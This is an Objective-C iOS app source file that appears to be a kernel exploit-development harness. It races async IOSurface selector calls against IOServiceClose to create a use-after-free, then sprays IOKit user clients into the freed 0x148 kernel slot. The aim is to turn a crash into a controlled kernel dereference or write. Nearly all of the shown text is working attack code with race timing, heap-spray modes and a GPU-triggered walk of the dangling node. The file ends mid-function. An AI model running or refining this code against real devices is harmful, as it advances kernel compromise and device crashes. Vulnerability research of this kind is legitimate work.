// main.reclaim.v2.m — IOSurface client-UAF *memory-reuse* experiments (A15 / 24A446).
//
// v5 (2026-11-19): copy of v4 with FIVE changes, all aimed at making the reclaim test
//   RELIABLE and OBSERVABLE. See out/WRITE-PRIMITIVE-A15-2026-11-19.md §14.17, §14.18.
//   (a) wake-port lifetime FIX. v4's callSelAsync did mach_port_allocate -> async call ->
//       mach_port_mod_refs(-1) immediately. The kernel's late reply then targets a dead
//       receive right and the process is killed with "ILLEGAL_MOVE on mach port ...
//       GUARD_TYPE_MACH_PORT" (observed: ReclaimA15-2026-11-19-161656.ips). A victim killed
//       at t=93 ms freezes nothing and its "no panic" run means nothing. v5 pre-allocates a
//       ring of `--wakeports` receive ports at startup, drains their replies on a helper
//       thread, and NEVER frees one -> the self-kill cannot happen.
//   (b) `--quiet-us N`: after each IOServiceClose in the race, sleep N us with NO sel17 spam,
//       so a concurrent sprayer owns the freed 0x148 slot BEFORE the next walk. This is the
//       "quiet window" that the race's own walks otherwise keep consuming. Default 0 (v4 shape).
//   (c) new mode `staged`: time-separated wire -> free -> QUIET -> controlled-walk rounds, so
//       the free and the walk are not interleaved by construction (the reclaim window is real,
//       not luck). `--staged-inflight 0|1` picks close-with-spinners-live (UAF source) vs
//       close-after-join (persistence test). Broadcast of the walk is `gpuTick()` (--broadcast 1).
//   (d) `--hold` now also applies to the `cand` spray (v4 drained cand every round, so a cand
//       placeholder could never be held at walk time).
//   (e) every NDJSON line is ALSO appended to Documents/reclaim.<tag>.<pid>.ndjson. tmp/ does
//       not survive the panic->recovery reboot, so a panicking run's own trace was previously
//       lost; Documents/ persists, so the trace survives and can be pulled after recovery.
//
// v4 (2026-11-19): copy of v3 with ONE behavioural change: a `--hold` flag that stops the
//   post-spray `ios` churn from calling poolDrain() every round, so the freshly opened
//   IOSurfaceRootUserClients stay ALIVE across rounds (up to POOL_MAX). Rationale: v3's
//   "positive same-zone control" opened a burst then IMMEDIATELY closed it (poolDrain), so at
//   the moment the ambient system broadcast walked the dangling notify node the freed 0x148
//   slot was again free/zeroed -> x0=0 (ORACLE-NULL). With --hold the slot stays owned by a
//   live client whose +0xd8 is a real IOLock; the broadcast then either completes the
//   lock/unlock (NO-NEW-PANIC) or dereferences a live kernel pointer (RECLAIM-DEREF-KERNEL).
//   See out/WRITE-PRIMITIVE-A15-2026-11-19.md §4. POOL_MAX raised 256 -> 4096.
//   NOTE: requires a rebuild + new CDHash (one on-line PPQ validation) before it can run.
//
// v2 (2026-11-18): identical to v1 except the default mode/duration are inert (see the note
// above gMode). v1 was built, installed and run on device; v2 exists so that an involuntary
// state-restoration relaunch cannot create a dangling node. Run history: RESULTS-2026-11-18.md.
//
// PURPOSE (see PROTOCOL.md and ../../sptm-resources .../out/ESCALATION-A15-client-primitive-2026-11-18.md):
//   The DoS repro is done (race -> lck_mtx_lock(NULL), x0=0 far=8). This harness asks
//   the next question: is the dangling IOSurfaceRootUserClient *slot* reusable, and if
//   so, does reusing it change the failure from a NULL deref into a controlled kernel
//   dereference / constrained write?
//
//   The only non-PAC use of the dangling client is  ldr x0,[client+0xd8] -> lck_mtx_lock.
//   So the whole experiment is: get something ELSE to own that freed 0x148 slot, and
//   observe what the panic report says about x0 (= [client+0xd8]) and far (= x0+8).
//
// WHY SINGLE PROCESS / TWO THREADS (corrected 2026-11-18):
//   iOS runs one process per bundle id (SpringBoard/FrontBoard single-instance), so a
//   "second process of the same binary" is NOT launchable — the second launch replaces the
//   first. The primary shape is therefore ONE process: a victim thread running the race and a
//   dedicated sprayer thread allocating into the freed slot concurrently (mode `race-spray`).
//   The separate `spray-*` modes are kept only for the two-bundle-id / two-device variant.
//   iOS 27 also needs one online PPQ validation per CDHash, so every variant lives in this
//   one binary. Nothing here rebuilds or re-signs the existing trusted FlightA15 app
//   (com.example.iosurface-flight.miphone).
//
// ROLES / MODES (argv:  --mode <name> [--dur S] [--rate-us U] [--broadcast 0|1] ...)
//   victim side:
//     race            open -> 16x sel17 async -> IOServiceClose -> render broadcast (control vs FlightA15)
//     race-nostop     same, but threads are never joined (frozen shape), process stays alive
//     race-spray      race-nostop + a concurrent sprayer thread (--post-spray <ios|data|cand|none>,
//                     --spray-dur S)  <-- PRIMARY reclaim test (same-process, single-instance safe)
//     staged          v5: sequential wire->free->quiet(--quiet-us / --staged-gap)->walk(gpuTick)
//                     rounds; --staged-inflight 0|1. The reclaim window is explicit, not luck.
//     hold            no UAF; stay alive (and optionally broadcast) so the node window stays open
//   sprayer side (standalone; two-bundle-id / two-device variant only):
//     spray-none      broadcast only                       (negative control: broadcast alone must not save it)
//     spray-ios       open bursts of IOSurfaceRootUserClient, keep them, broadcast  (POSITIVE control: same zone)
//     spray-data      churn unrelated-size kernel objects  (negative control: different zone/submap)
//     spray-cand      churn candidate-user-client services, broadcast
//     probe           enumerate IOKit services vs the 0x148 candidate class list; NO UAF interaction
//
// No kread/kwrite, no kernel patch, no jailbreak: pure user-space call surface.
// v1 has been built/signed/installed and run on device (see RESULTS-2026-11-18.md).

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <Metal/Metal.h>
#include <dlfcn.h>
#include <pthread.h>
#include <mach/mach.h>
#include <unistd.h>
#include <time.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>

#ifndef ISRACE_BUILD_ID
#define ISRACE_BUILD_ID "no-build-id"
#endif

static const int    kSelReg      = 17;
static const double kBudgetRace  = 21.0;

static FILE *gNd = NULL;
static FILE *gNdPersist = NULL;   // v5: same lines into Documents/ so a panicking run keeps its trace
static pthread_mutex_t gMx = PTHREAD_MUTEX_INITIALIZER;
static double gT0 = 0;
static io_service_t gSvc = 0;
// v2 CHANGE (2026-11-18): the *default* mode is now "probe" and a bare relaunch exits
// after a few seconds. Reason: iOS state restoration relaunches the last frontmost app at
// boot WITHOUT arguments; with the old default ("race-nostop") every restoration created a
// dangling notify node and turned an involuntary relaunch into a fresh panic (observed:
// panics with no launch behind them, e.g. 141032 / 143108 / 143432). A restored app must be
// inert. Nothing else changed from v1.
static char gMode[24]  = "probe";
static char gTag[32]   = "reclaim";
static double gDur     = 2.0;     // v2: short default so a bare (restored) launch exits quickly
static int  gRateUs    = 2000;
static int  gBroadcast = 1;
static int  gSweepSel  = 0;      // opt-in: call selectors 0..N on opened candidates (risky, see PROTOCOL.md)
static int  gBatch     = 32;
static char gPostKind[16] = "";   // spray kind run concurrently with the race: ios|data|cand|none
static double gSprayDur = 0;      // seconds the concurrent spray thread keeps allocating (0 = off)
static double gExitAfter = 0;     // seconds after t0 before the process exits (0 = stay alive forever)
static int  gHold      = 0;       // v4: post-spray ios HOLDS clients across rounds (no poolDrain)
                                  //     so the freed 0x148 slot stays owned by a LIVE client at
                                  //     broadcast time. v3 drained every round -> the slot was
                                  //     freed+zeroed again before the ambient broadcast -> x0=0.
static int  gQuietUs   = 0;       // v5: us of NO-sel17 quiet gap right after IOServiceClose, so a
                                  //     concurrent sprayer owns the freed 0x148 slot before the
                                  //     next walk. 0 = v4 behaviour.
static int  gWakeN     = 64;      // v5: size of the pre-allocated async wake-port ring (see wakeInit)
static int  gStagedInflight = 1;  // v5 staged: 1 = close with spinners still walking (UAF source),
                                  //            0 = stop all walks, then close (node-persistence test)
static double gStagedGap = 0;     // v5 staged: seconds of quiet between free and controlled walk
                                  //            (0 => use gQuietUs)

static double nowSec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec + ts.tv_nsec / 1e9;
}

// ---- ndjson (fsync per line: after a panic only flushed lines survive) ----
static void ND(NSString *s) {
    // v3: mirror every line to stderr so `devicectl ... launch --console` streams it live.
    // The app-container tmp log is invisible to the host while the process runs, so on a
    // panicking run the console is the only way to read the app's own trace.
    fprintf(stderr, "%s\n", [s UTF8String]);
    fflush(stderr);
    if (!gNd && !gNdPersist) return;
    pthread_mutex_lock(&gMx);
    if (gNd) {
        fprintf(gNd, "%s\n", [s UTF8String]);
        fflush(gNd);
        fsync(fileno(gNd));
    }
    if (gNdPersist) {
        fprintf(gNdPersist, "%s\n", [s UTF8String]);
        fflush(gNdPersist);
        fsync(fileno(gNdPersist));
    }
    pthread_mutex_unlock(&gMx);
}

static void note(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *m = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    ND([NSString stringWithFormat:@"{\"k\":\"@note\",\"t\":%.3f,\"m\":\"%@\"}", nowSec() - gT0, m]);
}

// ---------------- IOSurface (dlsym: avoids SDK header/link drift) ----------------
typedef struct __IOSurface *IOSurfaceRef_;
static IOSurfaceRef_ (*pCreate)(CFDictionaryRef);
static uint32_t       (*pGetID)(IOSurfaceRef_);
static void           (*pRelease)(IOSurfaceRef_);

static void loadIOSurface(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface",
        "/System/Library/Frameworks/IOSurface.framework/IOSurface",
        NULL
    };
    void *h = NULL;
    for (int i = 0; paths[i] && !h; i++) h = dlopen(paths[i], RTLD_LAZY);
    if (!h) { note(@"dlopen IOSurface failed: %s", dlerror()); return; }
    pCreate  = (void *)dlsym(h, "IOSurfaceCreate");
    pGetID   = (void *)dlsym(h, "IOSurfaceGetID");
    pRelease = (void *)dlsym(h, "IOSurfaceRelease");
    note(@"dlsym create=%d getID=%d release=%d", !!pCreate, !!pGetID, !!pRelease);
}

static IOSurfaceRef_ mkSurface(int w, int h) {
    if (!pCreate) return NULL;
    int bpe = 4, pf = 0x42475241; // 'BGRA'
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    const void *vk[4] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat") };
    const void *vv[4] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 4,
                                           &kCFTypeDictionaryKeyCallBacks,
                                           &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ s = pCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return s;
}

// ---------------- IOKit ----------------
static int findService(void) {
    const char *cand[] = { "IOSurfaceRoot", "IOCoreSurfaceRoot", "IOSurface", NULL };
    for (int round = 0; round < 40 && !gSvc; round++) {
        for (int i = 0; cand[i] && !gSvc; i++) {
            CFMutableDictionaryRef m = IOServiceMatching(cand[i]);
            if (!m) continue;
            io_iterator_t it = 0;
            if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it) continue;
            io_object_t o, first = 0;
            while ((o = IOIteratorNext(it))) { if (!first) first = o; else IOObjectRelease(o); }
            IOObjectRelease(it);
            if (first) {
                io_connect_t probe = 0;
                if (IOServiceOpen(first, mach_task_self(), 0, &probe) == KERN_SUCCESS) {
                    gSvc = first;
                    IOServiceClose(probe);
                    note(@"service %s round %d", cand[i], round + 1);
                } else {
                    IOObjectRelease(first);
                }
            }
        }
        if (!gSvc) usleep(100000);
    }
    return gSvc ? 0 : -1;
}

// sel17 requires the async shape: args+0x10 (reference array) must be non-NULL.
//
// v5 FIX — the wake port must OUTLIVE the kernel's late reply.
// v4 allocated a receive right, fired the async call, then immediately did
// mach_port_mod_refs(...,MACH_PORT_RIGHT_RECEIVE,-1). The kernel's reply (a send-once move derived
// from that right) then targeted a dead port and the task was killed:
//   "ILLEGAL_MOVE on mach port <n> (guarded with ...)"  subtype GUARD_TYPE_MACH_PORT
// (ReclaimA15-2026-11-19-161656.ips). A victim killed at t=93 ms frees nothing, so every
// "no panic" run of that shape was meaningless.
// v5 pre-allocates a ring of gWakeN receive ports once, keeps them for the process lifetime, and
// drains their replies on a helper thread. No port is ever freed -> no ILLEGAL_MOVE.
static mach_port_t gWake[512];
static int         gWakeCount = 0;
static volatile int gWakeRun = 0;
static pthread_t   gWakeTh;
static volatile int gWakeIdx = 0;

static int wakeInit(int n) {
    if (n > (int)(sizeof(gWake) / sizeof(gWake[0]))) n = (int)(sizeof(gWake) / sizeof(gWake[0]));
    for (int i = 0; i < n; i++) {
        mach_port_t p = MACH_PORT_NULL;
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS) continue;
        // add a send right so the kernel can address the port when it delivers the reply
        mach_port_insert_right(mach_task_self(), p, p, MACH_MSG_TYPE_MAKE_SEND);
        gWake[gWakeCount++] = p;
    }
    return gWakeCount;
}

static mach_port_t wakeGet(void) {
    if (gWakeCount == 0) return MACH_PORT_NULL;
    int i = __sync_fetch_and_add(&gWakeIdx, 1);
    return gWake[(unsigned)i % (unsigned)gWakeCount];
}

// Drain queued replies so a full queue can never stall the kernel's reply send. Polls without
// blocking; the queues are advisory (we do not care about the reply contents).
static void *wakeDrainLoop(void *arg) {
    (void)arg;
    struct { mach_msg_header_t h; uint8_t body[512]; } m;
    while (gWakeRun) {
        int drained = 0;
        for (int i = 0; i < gWakeCount; i++) {
            for (;;) {
                mach_msg_return_t r = mach_msg(&m.h, MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                                               0, sizeof(m), gWake[i], 0, MACH_PORT_NULL);
                if (r != MACH_MSG_SUCCESS) break;
                drained++;
                if (drained > 2000) break;
            }
        }
        if (drained == 0) usleep(500);
    }
    return NULL;
}

static kern_return_t callSelAsync(io_connect_t c, uint64_t *in) {
    mach_port_t wp = wakeGet();
    uint64_t ref = 0x1122334455667788ull;
    uint64_t soc = 0;
    return IOConnectCallAsyncMethod(c, kSelReg, wp, &ref, 1,
                                    NULL, 0, in, 24,
                                    NULL, (uint32_t *)&soc, NULL, NULL);
}

// ---------------- GPU broadcast trigger ----------------
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQ = nil;
static id<MTLTexture> gTex = nil;
static IOSurfaceRef_ gSurf = NULL;

static int gpuInit(int w, int h) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gSurf = mkSurface(w, h);
    if (!gSurf) return -2;
    MTLTextureDescriptor *d = [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                                                width:w height:h mipmapped:NO];
    d.usage = MTLTextureUsageRenderTarget | MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    gTex = [gDev newTextureWithDescriptor:d iosurface:(IOSurfaceRef)gSurf plane:0];
    if (!gTex) return -3;
    gQ = [gDev newCommandQueue];
    if (!gQ) return -4;
    return 0;
}

// Render into the IOSurface-backed texture and wait for completion. This is the
// AGX -> IOGPU -> IOSurface completion broadcast that walks root+0x188.
static int gpuTick(void) {
    @autoreleasepool {
        MTLRenderPassDescriptor *rp = [MTLRenderPassDescriptor renderPassDescriptor];
        rp.colorAttachments[0].texture = gTex;
        rp.colorAttachments[0].loadAction = MTLLoadActionClear;
        rp.colorAttachments[0].storeAction = MTLStoreActionStore;
        rp.colorAttachments[0].clearColor = MTLClearColorMake(0, 0, 0, 1);
        id<MTLCommandBuffer> cb = [gQ commandBuffer];
        id<MTLRenderCommandEncoder> e = [cb renderCommandEncoderWithDescriptor:rp];
        [e endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
        return (int)cb.status;
    }
}

// ---------------- candidate class list (from the 0x148 type-view census) ----------------
// IOKit class-name substrings to look for. Derived from the 24 signature groups of the
// 0x148 size class (out/ESCALATION-... §5.4). IOSurfaceRoot is the same-zone control.
static const char *kCandSubstr[] = {
    "IOSurfaceRoot",          // control: guaranteed same kalloc.type zone
    "M2Scaler", "IosaColorManager", "IOSurfaceAccelerator",
    "AUCUserClient", "com.apple.AUC",
    "IOTimeSync", "IOgPTP",
    "IOEthernetInterface", "IOEthernetController",
    "IODeblocker", "IOStorageFamily",
    "CoreAnalytics",
    "AppleHIDTransport", "AppleMultitouch", "AppleAtlantisProxHID",
    "ApplePPMAON", "AppleDialogSPMI", "AppleTMP468",
    "IOAccessoryHSAID", "IODPSwitch", "IOPCI2PCI",
    "persona",
    NULL
};

static int isCandidate(NSString *cls) {
    if (!cls) return 0;
    for (int i = 0; kCandSubstr[i]; i++)
        if ([cls rangeOfString:[NSString stringWithUTF8String:kCandSubstr[i]]].location != NSNotFound)
            return 1;
    return 0;
}

static NSString *copyClass(io_object_t o) {
    // Public path first; IOClass is the registry property that names the IOKit class.
    CFStringRef cls = (CFStringRef)IORegistryEntryCreateCFProperty(o, CFSTR("IOClass"),
                                                                  kCFAllocatorDefault, 0);
    if (cls) return (__bridge_transfer NSString *)cls;
    io_name_t nm; if (IORegistryEntryGetName(o, nm) == KERN_SUCCESS)
        return [NSString stringWithUTF8String:nm];
    return nil;
}

// probe: enumerate every IOKit service, keep the ones matching the candidate list, and
// try to open each. Pure measurement — touches nothing on the UAF path.
static void runProbe(double dur) {
    note(@"probe start dur=%.0f", dur);
    int seen = 0, matched = 0, opened = 0;
    for (int round = 0; (dur <= 0 || nowSec() - gT0 < dur); round++) {
        CFMutableDictionaryRef m = IOServiceMatching("IOService");
        io_iterator_t it = 0;
        if (!m || IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS) { usleep(200000); continue; }
        io_object_t o;
        while ((o = IOIteratorNext(it))) {
            seen++;
            NSString *cls = copyClass(o);
            if (isCandidate(cls)) {
                matched++;
                io_connect_t c = 0;
                kern_return_t kr = IOServiceOpen(o, mach_task_self(), 0, &c);
                if (kr == KERN_SUCCESS) { opened++; IOServiceClose(c); }
                ND([NSString stringWithFormat:
                    @"{\"k\":\"probe\",\"t\":%.3f,\"round\":%d,\"class\":\"%@\",\"open\":%d,\"kr\":%d}",
                    nowSec() - gT0, round, cls, (kr == KERN_SUCCESS), (int)kr]);
            }
            IOObjectRelease(o);
        }
        IOObjectRelease(it);
        ND([NSString stringWithFormat:
            @"{\"k\":\"probe\",\"ph\":\"round\",\"t\":%.3f,\"round\":%d,\"seen\":%d,\"matched\":%d,\"opened\":%d}",
            nowSec() - gT0, round, seen, matched, opened]);
        usleep(500000);
        seen = matched = opened = 0;
    }
    note(@"probe done");
}

// ---------------- victim: the race ----------------
static volatile int gRun = 0;
static volatile uint64_t gSent = 0, gOK = 0, gFail = 0;
static io_connect_t gConn = 0;
static uint64_t gIn[3] = { 0, 0, 0 };
static pthread_t gTh[16];
static int gNth = 0;

static void *spamSel17(void *arg) {
    (void)arg;
    io_connect_t c = gConn;
    uint64_t in[3] = { gIn[0], gIn[1], gIn[2] };
    while (gRun) {
        kern_return_t kr = callSelAsync(c, in);
        __sync_fetch_and_add(&gSent, 1);
        if (kr == KERN_SUCCESS) __sync_fetch_and_add(&gOK, 1);
        else                    __sync_fetch_and_add(&gFail, 1);
    }
    return NULL;
}

static void runRace(double budget, int join) {
    uint32_t sid = pGetID ? pGetID(gSurf) : 0;
    gIn[0] = 0; gIn[1] = sid; gIn[2] = 0;
    int it = 0;
    while (nowSec() - gT0 < budget) {
        it++;
        io_connect_t c = 0;
        if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
            note(@"iter %d open failed", it);
            usleep(1000);
            continue;
        }
        gConn = c;
        gSent = gOK = gFail = 0;
        gRun = 1;
        for (int i = 0; i < 16; i++) pthread_create(&gTh[i], NULL, spamSel17, NULL);
        gNth = 16;
        usleep(150 + (it % 24) * 90);          // 150 .. 2220 us jitter
        double tc0 = nowSec();
        IOServiceClose(c);
        double tc1 = nowSec();
        usleep(150);
        // v5: quiet window. Stop all sel17 walking for gQuietUs so a concurrent sprayer owns the
        // just-freed 0x148 slot before the next walk visits the dangling node.
        if (gQuietUs > 0) usleep((useconds_t)gQuietUs);
        gRun = 0;   // always stop the spinners (join=0 used to leak 16 threads per iter)
        if (join) {
            for (int i = 0; i < gNth; i++) pthread_join(gTh[i], NULL);
            gNth = 0;
        } else {
            // Do not join: a thread that is stuck in the kernel must stay stuck (that is the
            // frozen shape we want to reproduce). Detach so the live ones do not accumulate.
            for (int i = 0; i < gNth; i++) pthread_detach(gTh[i]);
            gNth = 0;
        }
        ND([NSString stringWithFormat:
            @"{\"k\":\"iter\",\"ph\":\"close\",\"t\":%.3f,\"i\":%d,\"sent\":%llu,\"ok\":%llu,\"fail\":%llu,"
             "\"close_us\":%.1f,\"joined\":%d,\"q_us\":%d}",
            tc0 - gT0, it, gSent, gOK, gFail, (tc1 - tc0) * 1e6, join, gQuietUs]);
        if (join) {
            usleep(2000);
            int st = gpuTick();
            ND([NSString stringWithFormat:
                @"{\"k\":\"iter\",\"ph\":\"gpu\",\"t\":%.3f,\"i\":%d,\"st\":%d}", nowSec() - gT0, it, st]);
            usleep(500);
        } else {
            // race-nostop: never join, never broadcast from A (we do not want A's own
            // broadcast to consume the window) -- keep the iteration pressure up and stay alive.
            usleep(500);
        }
    }
    note(@"race done iters=%d joined=%d", it, join);
}

// ---------------- sprayer ----------------
// Keep a rolling pool of live connections so the burst right after the victim's free
// hands the freed 0x148 slot back to us.
#define POOL_MAX 4096
static io_connect_t gPool[POOL_MAX];
static int gPoolN = 0;

static void poolDrain(void) {
    for (int i = 0; i < gPoolN; i++) if (gPool[i]) IOServiceClose(gPool[i]);
    gPoolN = 0;
}

static int poolFill(io_service_t svc, int n, const char *kind, int round) {
    int got = 0;
    for (int i = 0; i < n && gPoolN < POOL_MAX; i++) {
        io_connect_t c = 0;
        if (IOServiceOpen(svc, mach_task_self(), 0, &c) == KERN_SUCCESS) {
            gPool[gPoolN++] = c;
            got++;
            if (gSweepSel > 0) {
                // OPT-IN only. Calling unknown selectors is a confound and a real risk of an
                // unrelated panic (see PROTOCOL.md). Kept deliberately small and logged.
                uint8_t in[16]; memset(in, 0, sizeof(in));
                uint8_t out[64]; memset(out, 0, sizeof(out));
                for (uint32_t sel = 0; sel <= (uint32_t)gSweepSel; sel++) {
                    size_t osc = sizeof(out);
                    kern_return_t kr = IOConnectCallStructMethod(c, sel, in, sizeof(in), out, &osc);
                    ND([NSString stringWithFormat:
                        @"{\"k\":\"sweep\",\"ph\":\"sel\",\"sel\":%u,\"kr\":%d,\"osc\":%zu}",
                        sel, (int)kr, osc]);
                }
            }
        }
    }
    ND([NSString stringWithFormat:
        @"{\"k\":\"spray\",\"ph\":\"fill\",\"t\":%.3f,\"kind\":\"%s\",\"round\":%d,\"got\":%d,\"pool\":%d}",
        nowSec() - gT0, kind, round, got, gPoolN]);
    return got;
}

// Spray kinds:
//   ios  — open bursts of IOSurfaceRootUserClient, hold them, broadcast   (POSITIVE same-zone control)
//   data — churn small IOSurfaces (different size class/submap)           (negative control)
//   cand — open churn over every candidate 0x148 class that exists        (cross-type attempt)
//   none — broadcast only                                                 (negative control)
static void runSprayKind(const char *kind, double dur) {
    const int isIOS   = !strcmp(kind, "ios");
    const int isData  = !strcmp(kind, "data");
    const int isCand  = !strcmp(kind, "cand");
    const int nBroad  = !strcmp(kind, "none");
    note(@"spray start kind=%s dur=%.0f rate_us=%d batch=%d", kind, dur, gRateUs, gBatch);

    // For spray-data: a rolling set of small IOSurfaces (different size class than 0x148).
    enum { DSURF = 64 };
    static IOSurfaceRef_ dsurf[DSURF]; int dsurfN = 0;

    int round = 0;
    while (nowSec() - gT0 < dur) {
        round++;
        if (isIOS) {
            poolFill(gSvc, gBatch, "ios", round);
            if (gBroadcast) gpuTick();
            if (!gHold) poolDrain();   // v4: --hold keeps the clients (hold the reclaimed slot)
        } else if (isData) {
            for (int i = 0; i < DSURF && dsurfN < DSURF; i++) {
                IOSurfaceRef_ s = mkSurface(16, 16);
                if (s) dsurf[dsurfN++] = s;
            }
            if (gBroadcast) gpuTick();
            if (pRelease) for (int i = 0; i < dsurfN; i++) pRelease(dsurf[i]);
            dsurfN = 0;
        } else if (isCand) {
            // open churn over every candidate class that exists
            CFMutableDictionaryRef m = IOServiceMatching("IOService");
            io_iterator_t it = 0;
            int openedThisRound = 0;
            if (m && IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) == KERN_SUCCESS) {
                io_object_t o;
                while ((o = IOIteratorNext(it))) {
                    NSString *cls = copyClass(o);
                    if (isCandidate(cls)) {
                        io_connect_t c = 0;
                        if (IOServiceOpen(o, mach_task_self(), 0, &c) == KERN_SUCCESS) {
                            openedThisRound++;
                            if (gPoolN < POOL_MAX) gPool[gPoolN++] = c; else IOServiceClose(c);
                        }
                    }
                    IOObjectRelease(o);
                }
                IOObjectRelease(it);
            }
            ND([NSString stringWithFormat:
                @"{\"k\":\"spray\",\"ph\":\"cand\",\"t\":%.3f,\"round\":%d,\"opened\":%d,\"pool\":%d}",
                nowSec() - gT0, round, openedThisRound, gPoolN]);
            if (gBroadcast) gpuTick();
            if (!gHold) poolDrain();   // v5: --hold keeps cand placeholders too (v4 always drained)
        } else if (nBroad) {
            if (gBroadcast) gpuTick();
        }
        usleep(gRateUs);
    }
    note(@"spray done rounds=%d", round);
}

// spray-<kind> modes: the whole process is just the sprayer (used when a second
// bundle id / second device is available; see PROTOCOL.md §2 for why same-process is
// the primary shape on iOS single-instance).
static void runSpray(double dur) {
    const char *kind = "ios";
    if      (!strcmp(gMode, "spray-ios"))  kind = "ios";
    else if (!strcmp(gMode, "spray-data")) kind = "data";
    else if (!strcmp(gMode, "spray-cand")) kind = "cand";
    else if (!strcmp(gMode, "spray-none")) kind = "none";
    runSprayKind(kind, dur);
}

// The same-process victim+sprayer shape: the race runs in the dispatch thread while a
// dedicated sprayer thread keeps allocating into the freed 0x148 slot from t0. If the
// sprayer's log keeps advancing after the race log stops, the freeze is per-thread (good);
// if the spray log stops at the same instant, the whole process is wedged (also a datum).
static void *sprayerThread(void *arg) {
    (void)arg;
    @autoreleasepool { runSprayKind(gPostKind, gSprayDur); }
    note(@"sprayer thread exit");
    return NULL;
}

static void runRaceSpray(double raceBudget, int join) {
    pthread_t st;
    int haveSprayer = (gPostKind[0] && gSprayDur > 0);
    if (haveSprayer) pthread_create(&st, NULL, sprayerThread, NULL);
    else note(@"no concurrent sprayer (postKind='%s' sprayDur=%.0f)", gPostKind, gSprayDur);
    runRace(raceBudget, join);
    if (haveSprayer) { pthread_join(st, NULL); note(@"race-spray done"); }
}

// v5 staged: the reclaim window is made EXPLICIT instead of relying on the race's own walks.
// Each round:
//   wire  : open a victim connection and spam sel17 (registers the notify node for gSurf)
//   free  : IOServiceClose(victim)                    -> the 0x148 slot is freed
//   quiet : sleep gap seconds with NO sel17 and NO broadcast (the sprayer owns the slot)
//   walk  : ONE controlled gpuTick() (only with --broadcast 1) -> the walk visits the node
// (a) the free and the walk are separated in time, so the sprayer's allocations land before the
//     walk rather than competing with it;
// (b) `--staged-inflight 1` closes with the spinners still walking (the UAF source we know works);
//     `--staged-inflight 0` stops every walk first, then closes -- if a panic still lands later it
//     proves the dangling node PERSISTS after close (a "quiet window" is meaningful).
static void runStaged(double dur) {
    double gap = (gStagedGap > 0) ? gStagedGap : (double)gQuietUs / 1e6;
    if (gap < 0) gap = 0;
    if (gap > 20) gap = 20;
    note(@"staged start dur=%.0f gap=%.3fs inflight=%d broadcast=%d", dur, gap, gStagedInflight, gBroadcast);
    int round = 0;
    while (nowSec() - gT0 < dur) {
        round++;
        io_connect_t c = 0;
        if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
            note(@"staged %d open failed", round);
            usleep(1000);
            continue;
        }
        gConn = c; gSent = gOK = gFail = 0;
        gRun = 1;
        for (int i = 0; i < 16; i++) pthread_create(&gTh[i], NULL, spamSel17, NULL);
        gNth = 16;
        usleep(150 + (round % 24) * 90);

        double tc0 = nowSec(), tc1;
        if (gStagedInflight) {
            tc1 = tc0;
            IOServiceClose(c);              // free while the walk is in flight (UAF source)
            tc1 = nowSec();
            gRun = 0;
            for (int i = 0; i < gNth; i++) pthread_detach(gTh[i]);   // never join a stuck kernel thread
            gNth = 0;
        } else {
            gRun = 0;                       // stop every walk, let them exit cleanly first
            for (int i = 0; i < gNth; i++) pthread_join(gTh[i], NULL);
            gNth = 0;
            IOServiceClose(c);              // free with no walk in flight
            tc1 = nowSec();
        }
        ND([NSString stringWithFormat:
            @"{\"k\":\"iter\",\"ph\":\"close\",\"t\":%.3f,\"i\":%d,\"sent\":%llu,\"ok\":%llu,\"fail\":%llu,"
             "\"close_us\":%.1f,\"staged\":1,\"inflight\":%d}",
            tc0 - gT0, round, gSent, gOK, gFail, (tc1 - tc0) * 1e6, gStagedInflight]);

        if (gap > 0) usleep((useconds_t)(gap * 1e6));       // QUIET window
        if (gBroadcast) {
            int st = gpuTick();                             // controlled walk
            ND([NSString stringWithFormat:
                @"{\"k\":\"iter\",\"ph\":\"gpu\",\"staged\":1,\"t\":%.3f,\"i\":%d,\"st\":%d}",
                nowSec() - gT0, round, st]);
        }
        usleep(200);
    }
    note(@"staged done rounds=%d", round);
}

static void runHold(double dur) {
    note(@"hold start dur=%.0f broadcast=%d", dur, gBroadcast);
    while (nowSec() - gT0 < dur) { if (gBroadcast) gpuTick(); usleep(gRateUs); }
    note(@"hold done");
}

// ---------------- app ----------------
@interface SceneDelegate : UIResponder <UIWindowSceneDelegate>
@property (nonatomic, strong) UIWindow *window;
@end
@implementation SceneDelegate
- (void)scene:(UIScene *)scene willConnectToSession:(UISceneSession *)session
      options:(UISceneConnectionOptions *)co {
    (void)session; (void)co;
    if (![scene isKindOfClass:[UIWindowScene class]]) return;
    self.window = [[UIWindow alloc] initWithWindowScene:(UIWindowScene *)scene];
    UIViewController *root = [UIViewController new];
